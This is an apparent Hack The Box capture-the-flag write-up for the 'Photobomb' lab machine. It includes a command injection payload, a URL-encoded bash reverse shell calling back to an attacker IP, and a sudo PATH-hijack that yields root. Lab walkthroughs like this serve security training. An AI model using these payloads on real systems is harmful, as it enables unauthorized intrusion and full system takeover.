# Photobomb

> 🌐 **Web version (formatted with diagrams):** [imagitech.online/writeups/hackthebox/photobomb](https://imagitech.online/writeups/hackthebox/photobomb)

[Machine link](https://app.hackthebox.com/machines/Photobomb)

---

## Machine Information

| | |
|---|---|
| **Name** | Photobomb |
| **Platform** | Hack The Box |
| **Difficulty** | Easy |
| **Target** | 10.129.228.60 |
| **Attack vector** | Credentials in JavaScript, blind command injection, PATH hijack via sudo |

Open ports:

```text
22    SSH     OpenSSH 8.2p1
80    HTTP    nginx 1.18.0 (Ubuntu)
```

---

## Nmap

```bash
nmap -sC -A 10.129.228.60
```

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.5
80/tcp open  http    nginx 1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to http://photobomb.htb/
```

---

## Task 1: nginx version

**Answer:** `1.18.0`

The nmap scan shows `nginx/1.18.0 (Ubuntu)` in the `Server` header. Add the hostname from the redirect to `/etc/hosts`:

```bash
echo "10.129.228.60 photobomb.htb" | sudo tee -a /etc/hosts
```

---

## Task 2: JavaScript file in the header

View the page source with `Ctrl+U` and read the `<head>` section:

![Page source showing the photobomb.js script tag](../../../screenshots/photobomb-page-source.png)

**Answer:** `photobomb.js`

---

## Task 3: Printer credentials and parameters

Open `photobomb.js`. It builds the link to `/printer` from credentials embedded in the source:

![photobomb.js showing the credentials used for /printer](../../../screenshots/photobomb-js-credentials.png)

The credentials are `ph0t0:b0…b!`. Visiting `/printer` shows the photo form with a file type and size options:

![The printer form with file type and dimensions options](../../../screenshots/photobomb-printer-form.png)

After clicking download, intercept the request in Burp Suite and send it to Repeater:

![Intercepted POST /printer request](../../../screenshots/photobomb-intercept.png)

The body contains three parameters:

```text
photo=vouicu-apostol-M_MWER49YaD-M_unsplash.jpg&filetype=png&dimensions=3000x2000
```

**Answer:** `dimensions`

---

## Task 4: Blind command injection

Append `;sleep+5` to each parameter value in Repeater and watch for a delay. The delay happens when the payload is in `filetype`:

![Repeater showing the 500 response and delay after injecting into filetype](../../../screenshots/photobomb-sleep-test.png)

**Answer:** `filetype`

---

## User Flag

Use the injection point to obtain a reverse shell. Raw payload:

```text
;bash -c 'bash -i >& /dev/tcp/10.10.14.173/4444 0>&1' #
```

URL-encoded:

```text
;bash+-c+'bash+-i+>%26+/dev/tcp/10.10.14.173/4444+0>%261'+%23
```

Start a listener and send the request:

![Netcat listener receiving the shell as wizard](../../../screenshots/photobomb-reverse-shell.png)

```text
wizard@photobomb:~$ ls
photobomb  user.txt
wizard@photobomb:~$ cat user.txt
b905…fc382
```

---

## Task 6: Sudo-enabled script

Get a proper interactive shell, then check sudo:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
sudo -l
```

```text
User wizard may run the following commands on photobomb:
    (root) SETENV: NOPASSWD: /opt/cleanup.sh
```

**Answer:** `/opt/cleanup.sh`

---

## Task 7: Disabled binary in /opt/.bashrc

Diff the custom bashrc against the system default:

```bash
diff /opt/.bashrc /etc/bash.bashrc
```

```text
# Jameson: caused problems with testing whether to rotate the log file
enable -n [ # ]
```

`enable -n [` disables the `[` shell builtin, so the script falls back to the external binary:

```bash
type -a [
# [ is a shell builtin
# [ is /usr/bin/[
# [ is /bin/[
```

**Answer:** `[`

---

## Root Flag

Read the sudo-enabled script:

```bash
cd /opt
cat cleanup.sh
```

```bash
#!/bin/bash
. /opt/.bashrc
cd /home/wizard/photobomb

# clean up log files
if [ -s log/photobomb.log ] && ! [ -L log/photobomb.log ]
then
  /bin/cat log/photobomb.log > log/photobomb.log.old
  /usr/bin/truncate -s0 log/photobomb.log
fi

# protect the priceless originals
find source_images -type f -name '*.jpg' -exec chown root:root {} \;
```

The script sources `/opt/.bashrc`, which disables the `[` builtin. Because `sudo` allows `SETENV`, we can prepend our own directory to `PATH`. Create a fake `find` that runs bash, make it executable, and invoke the script from `/tmp`:

```bash
cd /tmp
echo bash > find
chmod 777 find
sudo PATH=$PWD:$PATH /opt/cleanup.sh
```

The external `[` fails open and our `find` is executed as root:

```text
root@photobomb:/home/wizard/photobomb# cd /root
root@photobomb:~# cat root.txt
776b…fb85
```

![You have solved Photobomb](../../../screenshots/photobomb-solved.png)
